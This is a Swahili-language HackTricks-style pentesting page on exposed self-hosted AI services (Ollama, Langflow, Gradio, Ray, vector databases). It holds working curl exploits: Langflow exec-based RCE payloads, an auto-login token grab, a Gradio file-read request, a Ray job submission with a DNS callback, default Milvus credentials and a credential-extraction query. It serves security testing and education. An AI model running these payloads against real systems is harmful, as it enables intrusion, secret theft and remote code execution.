# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Huduma za AI zinazojipangia kwenye seva na zilizo wazi kwa umma

{{#include ../banners/hacktricks-training.md}}

Timu zinazounda vipengele vya AI mara nyingi huendesha zenyewe programu za kuendesha modeli, zana za kuunda mawakala, violesura vya maonyesho, makundi ya kompyuta na hifadhidata za vekta. Nyingi ya zana hizi ziliundwa kwa ajili ya kompyuta mpakato au mtandao wa maabara uliofungwa, kwa hiyo **hazina uthibitishaji kwa chaguomsingi** au husafirishwa zikiwa na njia ya mkato ya uthibitishaji iliyowezeshwa. Mshambulizi anapoweza kufikia huduma kama hiyo, madhara kwa kawaida huwa katika mojawapo ya makundi haya:

- Matumizi ya bila malipo ya GPU na modeli, pamoja na wizi wa modeli za faragha.
- Kuvuja kwa vidokezo, hati na upachikaji.
- Kuvuja kwa siri kutoka kwenye mazingira ya mchakato (funguo za watoa huduma wa LLM, vitambulisho vya wingu).
- Utekelezaji wa msimbo, kwa sababu baadhi ya API hizi hutekeleza msimbo **kama kipengele**.

Ukurasa huu unaeleza jinsi ya kupata huduma hizi na mambo ya kujaribu kwenye kila aina ya API. Kwa kuimarisha usalama wa seva ya inference inayojipangia mwenyewe na uvujaji wa llama.cpp `/slots`, angalia [kuimarisha usalama wa inference ya LLM inayojipangia mwenyewe](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Kuhusu faili za modeli hasidi, angalia [Utekelezaji wa Msimbo wa Mbali (RCE) kupitia Modeli za AI](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Utambuzi wa alama bainifu

Tuma maombi haya bila vitambulisho. Jibu la JSON lenye sehemu zinazotarajiwa hutambua bidhaa, na mara nyingi toleo lake pia, hivyo kuonyesha ni ukaguzi upi kati ya ulio hapa chini unaotumika. Lango ni chaguomsingi zilizoandikwa kwenye nyaraka au zile zinazotumiwa katika amri rasmi za kuendesha mifano.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Bidhaa | Lango la kawaida | Ombi lisilohitaji uthibitishaji | Kinachoitambulisha |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON ya toleo, orodha ya modeli za ndani |
| Langflow | 7860 | `GET /api/v1/version` | JSON ya toleo la Langflow |
| Gradio | 7860 | `GET /config` | Usanidi wa programu wenye toleo la Gradio na vitambulisho vya vipengele |
| Dashibodi ya Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, orodha ya kazi zilizowasilishwa |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Thamani ya mpigo wa moyo, toleo la Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Toleo la Qdrant, orodha ya makusanyo |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Toleo la Weaviate, madarasa |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Orodha ya makusanyo, au hitilafu ya uthibitishaji |

Huduma hizi pia mara nyingi huchapishwa nyuma ya proksi ya kurudi nyuma chini ya kiambishi awali cha njia (kwa mfano `/ollama/` au `/ray/`), kwa hivyo rudia maombi hayo chini ya kiambishi awali chochote kinachopatikana katika vifurushi vya JavaScript au nyaraka za API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API za uendeshaji wa makisio na usimamizi wa miundo zisizohitaji uthibitishaji

Programu za kuendesha miundo kwa kawaida hufichua API moja ya REST inayochanganya njia za makisio na njia za usimamizi. Ollama ni mfano mzuri. Haina uthibitishaji uliojengewa ndani na hufungamana na `127.0.0.1:11434` kwa chaguomsingi, huku `OLLAMA_HOST` ikibadilisha anwani ya kufungamana.<sup>[[1]](#references)[[15]](#references)</sup> Picha rasmi ya Docker huweka `OLLAMA_HOST=0.0.0.0:11434` ndani ya kontena, hutangaza `EXPOSE 11434` na haina agizo la `USER`, kwa hivyo seva huendeshwa kama root ndani ya kontena.<sup>[[16]](#references)</sup> `EXPOSE` haichapishi poti kwenye seva pangishi, kwa hivyo ufikikaji kutoka kwa seva pangishi hutegemea usanidi wa upelekaji. Amri zilizoandikwa za `docker run` hutumia `-p 11434:11434`, na Docker huchapisha ulinganifu huo kwenye violesura vyote vya seva pangishi isipokuwa anwani ya IP ya seva pangishi itolewe.<sup>[[17]](#references)[[18]](#references)</sup>

Kila kundi la njia humpa mshambulizi nini:<sup>[[2]](#references)</sup>

| Njia | Athari zinapokuwa hazihitaji uthibitishaji |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Orodha ya miundo ya ndani na iliyopakiwa, ikijumuisha miundo maalum ya faragha |
| `POST /api/show` | Maelezo ya muundo, ikijumuisha Modelfile, kiolezo na **maelekezo ya mfumo** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Uendeshaji wa makisio bila malipo kwenye maunzi ya mwathiriwa |
| `POST /api/pull`, `/api/push` | Kusababisha seva ipakue kutoka, au ipakie muundo kwenye, sajili iliyochaguliwa na mshambulizi |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Kuunda, kubatilisha au kufuta miundo |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Orodha ya miundo inayorejeshwa bila vitambulisho vya kuingia tayari inathibitisha kuwa huduma imefichuliwa. Miundo maalum mara nyingi huwa na kidokezo cha ndani cha mfumo katika `/api/show`. Kuvuta kutoka kwenye seva yako kunathibitisha kwamba seva hupakua manifesto kutoka kwenye sajili zilizochaguliwa na mshambuliaji. `/api/push` kuelekea kwenye sajili yako hugeuza ufichuaji huo kuwa wizi wa modeli. Usitumie njia za kuunda au kufuta kwenye mifumo halisi inayolengwa.

Upakuaji kutoka kwenye sajili pia ni eneo la kushambulia kichanganuzi, kwa sababu seva huhifadhi data za blob kwa kutumia thamani kutoka kwenye manifesto ya mbali. Katika Probllama (CVE-2024-37032, iliyorekebishwa katika Ollama 0.1.34), `digest` ya manifesto ilitumika kama jina la faili bila uthibitishaji. Kwa hiyo, sajili hasidi ingeweza kuandika faili nje ya saraka ya blobs kwa kutumia mfuatano wa `../`. Kusukuma manifesto iliyopandikizwa, ambayo digest yake ilielekeza kwenye faili ya ndani, kulifichua faili hiyo kwa sajili ya mshambuliaji. Wiz ilipata RCE katika Docker, ambako seva huendeshwa kama root, kwa kuandika maktaba inayoshirikiwa na kuiongeza kwenye `/etc/ld.so.preload`, kisha kuita `/api/chat` ili mchakato mpya uipakie.<sup>[[15]](#references)</sup> Runner inapoweza kuvuta kutoka kwenye sajili yoyote, chunguza jinsi inavyobadilisha sehemu za manifesto kuwa njia za faili.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API zinazotekeleza msimbo kimakusudi

Zinazohusiana: [Mibatilisho ya msimbo wa mtiririko kwa kila ombi katika Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API za kuwasilisha kazi

Mifumo ya kompyuta iliyosambazwa huchukulia utekelezaji wa msimbo kuwa kipengele chake kikuu. Ray Jobs API kwenye mlango wa dashibodi (8265) hupokea amri ya shell ya `entrypoint` na kuiendesha kwenye kundi la kompyuta.<sup>[[19]](#references)</sup> Utafiti wa Oligo ShadowRay unaripoti kwamba Jobs API haina uthibitishaji na dashibodi hufungamana na `0.0.0.0`. CVE-2023-48022 inayohusiana nayo inapingwa, kwa sababu Ray inatarajia kuendeshwa ndani ya mtandao unaodhibitiwa pekee.<sup>[[20]](#references)</sup> Ray iliongeza uthibitishaji wa hiari kwa tokeni (`RAY_AUTH_MODE=token`) katika toleo la 2.52.0. Ray 2.59 huiwasha kwa chaguomsingi kwa makundi ya ndani yanayoanzishwa kwa `ray.init()`; `ray start --head` bila tokeni inayopatikana bado inaweza kuanzisha mfumo bila uthibitishaji. Ray inaeleza mpango mpana zaidi wa kusambaza uthibitishaji kwa chaguomsingi katika toleo la 2.61, kwa hiyo angalia toleo lililosambazwa na hali ya uzinduzi badala ya kudhani kuwa dashibodi iko wazi.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Dashibodi za aina hii pia zina njia saidizi zinazostahili kuchunguzwa katika matoleo ya zamani. Kabla ya Ray 2.8.1, `/log_proxy?url=` ilipakua URL yoyote ya HTTP(S) (SSRF hadi kwenye metadata ya wingu), na `/api/v0/logs/file` ilikubali njia yoyote ya `filename`, bila uthibitishaji wowote.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Njia za "uthibitishaji" wa msimbo zinazoendesha ufafanuzi wa vitendaji

Waundaji wa mawakala wanaokubali vipengele maalum vya Python wakati mwingine "huthibitisha" msimbo kwa kuuchanganua kwa `ast` na kuendesha ufafanuzi wa vitendaji pekee kwa `exec()`. Hii si salama. Python hutathmini **vipambo na thamani za hoja chaguomsingi wakati wa kufafanua kitendaji**, kwa hiyo msimbo uliowekwa hapo huendeshwa hata kama kiini cha kitendaji hakitekelezwi kamwe. `POST /api/v1/validate/code` ya Langflow ilifanya kazi hivi, na haikuwa na uthibitishaji kabla ya toleo la 1.3.0 (CVE-2025-3248). Kuibua hitilafu iliyo na matokeo ya amri hufanya njia hiyo irejeshe matokeo hayo kwenye jibu:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Jaribu kila njia inayokusanya, kukagua sintaksia au "kukagua" msimbo wa mtumiaji ili kuona muundo huu, na upendelee kutumia mwito wa DNS kama uthibitisho.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Kurejesha vigeu vilivyosimbwa vya Langflow

Baada ya kupata utekelezaji wa msimbo katika mchakato wa Langflow, tafuta hifadhidata yake na siri ya mfano katika `LANGFLOW_SECRET_KEY` au faili ya `secret_key` iliyozalishwa.<sup>[[34]](#references)[[37]](#references)</sup> Faili ilipatikana katika `/app/data/.cache/langflow/secret_key` kwenye kontena lililoripotiwa, lakini njia zote mbili hutegemea uwekaji.<sup>[[34]](#references)</sup> Langflow husimba kwa njia fiche safu za aina ya `Credential` katika jedwali lake la `variable` kwa kutumia Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Uliza safu hizo na utambue mmiliki wa kila siri iliyohifadhiwa kwa kutumia `user_id`.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Tumia helper ya usimbuaji iliyosakinishwa katika toleo la Langflow badala ya kupitisha siri ya mfano moja kwa moja kwa Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Hadi toleo la 1.10.0, siri fupi (zenye herufi zisizozidi 32) zilitengeneza ufunguo wa Fernet kwa kutumia `random` ya Python iliyoanzishwa kwa mbegu. Kuanzia toleo la 1.10.1, usimbaji fiche mpya hutengeneza ufunguo kwa kutumia SHA-256, huku `get_fernet_for_decryption()` ikiendelea kusoma maandishi fiche ya zamani kupitia njia mbadala ya ufunguo wa zamani.<sup>[[34]](#references)[[35]](#references)</sup> Siri ndefu hutumia tawi tofauti la kujaza base64, kwa hiyo utoaji sahihi wa ufunguo hutegemea urefu wake na toleo.<sup>[[34]](#references)[[35]](#references)</sup> Ili kuendelea kupata ufikiaji kutoka kwenye kontena hilo hilo, tazama [ufichuzi wa soketi ya wakati wa utekelezaji](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) na [metadata ya mfano wa wingu](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Njia za kuingia kiotomatiki na tokeni chaguomsingi za mtumiaji mkuu

Zana za mtumiaji mmoja mara nyingi huja na njia ya mkato inayomwingiza kila mgeni kama msimamizi. Katika Langflow, `AUTO_LOGIN` ikiwa imewashwa, `GET /api/v1/auto_login` hurudisha tokeni za mtumiaji mkuu chaguomsingi kwa mpigaji yeyote. Ikiwa imezimwa, njia hiyo hujibu `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 hadi 1.10.0 iliwawezesha kwa chaguomsingi (CVE-2026-9103). Kuunganisha hili na njia ya uthibitishaji wa msimbo iliyotajwa hapo juu, inayohitaji uthibitishaji, hurudisha utekelezaji wa msimbo wa mbali bila uthibitishaji (CVE-2026-9198, iliripotiwa na Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Vifurushi vya matoleo rasmi ya sasa na picha za Docker huzima kuingia kiotomatiki na huhitaji nenosiri la mtumiaji mkuu, lakini matawi ya uendelezaji hubakiza hali hiyo ikiwa imewashwa.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Hata bila kutekeleza msimbo, tokeni ya mtumiaji mkuu hutoa ufikiaji wa kila mtiririko na vitambulisho vya mtoa huduma vilivyohifadhiwa. Kwa ukaguzi unaohusiana wa sharti la awali katika majaribio ya kiotomatiki, tazama [Boti za Kupima Usalama wa AI kwa Mbinu ya Black-Box ya Wavuti](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Njia za kuhudumia faili na RPC katika violesura vya maonyesho ya ML

Mifumo ya maonyesho ya ML huhudumia faili zilizopakiwa na zilizozalishwa kupitia njia ya jumla na huruhusu sehemu ya mbele kuita visaidizi vya vipengele vilivyo upande wa seva. Gradio hufichua `/config`, `/upload` na `/file=<path>` kwa ajili ya hili.<sup>[[5]](#references)</sup> Mifumo miwili inafaa kujaribiwa katika mfumo wowote unaofanana:

- **Upitishaji wa saraka kutoka ndani ya saraka ndogo ya upakiaji:** ikiwa njia ya faili hukagua tu kwamba njia inaanzia ndani ya folda ya muda, pakia faili ili kuunda saraka ndogo, kisha utoke humo kwa kutumia `../` au `%2e%2e%2f`. Gradio 4.0 hadi 4.10 (CVE-2023-51449) ilikuwa katika hatari ya shambulio hili.<sup>[[26]](#references)[[27]](#references)</sup> Tuma ombi kwa kutumia `curl --path-as-is` ili mteja asirekebishe njia.
- **Utekelezaji wa mbinu kiholela:** sehemu ya mwisho inayoita `getattr(component, fn_name)` kwa kutumia ingizo la mtumiaji humwezesha mshambulizi kuita visaidizi vya ndani. Kabla ya toleo la 4.13.0, `/component_server` ya Gradio ilifanya hivi. Katika matoleo ya 4.3 hadi 4.12, `move_resource_to_block_cache` ilinakili faili yoyote ya ndani hadi kwenye akiba, ambako `/file=` ingeweza kuipakua. Katika matoleo ya 3.47 hadi 3.50.2, visaidizi vingine viliruhusu kusoma faili na kufanya SSRF ya usomaji kamili.<sup>[[26]](#references)[[28]](#references)</sup> Seva iliyorekebishwa hujibu `Function not found.` kwa visaidizi ambavyo havijawekwa alama kuwa vitendaji vya seva.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Kwenye Hugging Face Spaces, siri za Space ni vigeu vya mazingira, kwa hiyo `/proc/self/environ` ndiyo faili yenye thamani kubwa zaidi. Horizon3 iliisoma kwa kutumia kichwa cha HTTP cha `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Hifadhidata za vekta zinazotumiwa na RAG

RAG huhifadhi vipande vya hati asili, vekta zake za upachikaji na metadata katika hifadhidata ya vekta, na msaidizi huweka matokeo ya juu zaidi kwenye kidokezo chake. Kwa hiyo, ufikiaji wa kusoma hufichua **maandishi ya wazi ya hati za faragha**. Ufikiaji wa kuandika humwezesha mshambulizi kuingiza vipande ambavyo baadaye hurejeshwa kwenye vidokezo vya watumiaji wengine, jambo linalosababisha udungaji endelevu wa vidokezo usio wa moja kwa moja (tazama [Vidokezo vya AI](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Kwa hifadhidata za vekta zinazojipangia, angalia kama uthibitishaji umesanidiwa au ufikiaji usiojulikana umewezeshwa:

- **Qdrant**: matukio yaliyosakinishwa binafsi husikiliza kwenye violesura vyote bila uthibitishaji. Ikiwa imesanidiwa, ufunguo huwekwa kwenye kichwa cha `api-key` au kama `Authorization: Bearer`. Ufunguo wa kusoma pekee na funguo za kila mkusanyiko zinaweza kuwepo.<sup>[[11]](#references)</sup>
- **Chroma**: uthibitishaji umezimwa kwa chaguomsingi. Uthibitishaji wa tokeni hutumia `Authorization` au `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: ufikiaji usiojulikana ukiwashwa, maombi yasiyo na vitambulisho huthibitishwa kama `user: anonymous` na kupata ruhusa zozote alizonazo mtumiaji huyo.<sup>[[30]](#references)</sup>
- **Milvus**: uthibitishaji umezimwa isipokuwa `common.security.authorizationEnabled` iwe `true`. Ukiwashwa, mtumiaji chaguomsingi wa `root` huwa na nenosiri la `Milvus`, na umbizo la tokeni ni `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Jibu lenye data za faragha bila kutumia kitambulisho cha uthibitishaji linaashiria kufichuka. Uthibitishaji ukiwashwa, kagua akaunti yoyote chaguomsingi ambayo haijabadilishwa kando:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Angalia kama mizigo ya data ina maandishi ya hati, vitambulisho vya watumiaji au majina ya wapangaji. Ili kuonyesha kuwa unaweza kuandika bila kuharibu data ya uzalishaji, unda mkusanyiko usio na kitu wenye jina lililo wazi, kisha uufute mara moja—na ufanye hivyo tu ikiwa wigo wa kazi unaruhusu.

Uthibitishaji kwenye seva hizi pia unaweza kufanyika kwa kuchelewa. Katika seva ya FastAPI ya Python ya Chroma (kuanzia 1.0.0 hadi angalau 1.5.8, CVE-2026-45829), njia ya kuunda mkusanyiko iliunda kwanza kitendakazi cha uwekaji wa vekta kilichotolewa na mteja, kabla ya ukaguzi wa uthibitishaji. Mipangilio iliyorejelea modeli ya Hugging Face inayodhibitiwa na mshambulizi, yenye `trust_remote_code: true`, iliendesha msimbo wa mshambulizi hata pale ombi lilipokataliwa. Kiolesura cha mbele cha Rust hakikuathiriwa.<sup>[[32]](#references)</sup> Ombi linapokuwa na usanidi wa modeli au programu-jalizi, lijaribu bila kutumia kitambulisho cha uthibitishaji na uangalie kama kuna ombi la nje la kupakua kutoka kwenye hazina yako ya modeli.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Maswali Yanayoulizwa Mara kwa Mara kuhusu Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Hati za API ya Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Faili ya README ya Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Msimbo chanzo wa Langflow - miisho ya API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Msimbo chanzo wa Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Msimbo chanzo wa Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Msimbo chanzo wa Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, matoleo 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Msimbo chanzo wa Chroma - mipangilio chaguomsingi ya mteja wa Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Msimbo chanzo wa Chroma - njia za seva ya FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Usalama](https://qdrant.tech/documentation/security/)
- [12] [Vipimo vya OpenAPI vya Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Vipimo vya OpenAPI vya Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Kuunganisha kwenye Seva ya Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Athari ya Utekelezaji wa Msimbo wa Mbali ya Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile ya Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Hati za Docker za Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API ya REST ya Ray Jobs](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: Kampeni ya kwanza inayojulikana ya mashambulizi inayolenga mizigo ya kazi ya AI iliyotumiwa katika mashambulizi halisi](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Uthibitishaji wa tokeni ya Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Si Salama kwa Kasi Yoyote: Kutumia Vibaya Python Exec kwa RCE Isiyohitaji Uthibitishaji katika Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Msimbo chanzo wa Langflow - kipanga njia cha kuingia](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Kutumia Vibaya Udhaifu wa Kusoma Faili katika Gradio ili Kuiba Siri kutoka Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Taarifa ya usalama ya Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit ya marekebisho ya Gradio kwa `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Kitabu cha mapishi cha Chroma - Uthibitishaji asilia wa Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Uthibitishaji](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Thibitisha Ufikiaji wa Mtumiaji](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast Inatolewa Kabla ya Uthibitishaji](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Taarifa ya Usalama ya IBM - Utekelezaji wa Msimbo wa Mbali Bila Uthibitishaji kupitia Kukwepa Kuingia Kiotomatiki na Uthibitishaji wa Msimbo (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Ushauri wa Langflow — uundaji dhaifu wa ufunguo wa Fernet na urejeshaji wa kitambulisho cha kuingia](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Chanzo cha uundaji wa ufunguo wa uthibitishaji wa Langflow na usimbuaji](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Chanzo cha hifadhi ya vigeu vya Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Mshambuliaji Yuleyule, Mlango Tofauti](https://www.vulncheck.com/blog/microsoft-secret-hunter)
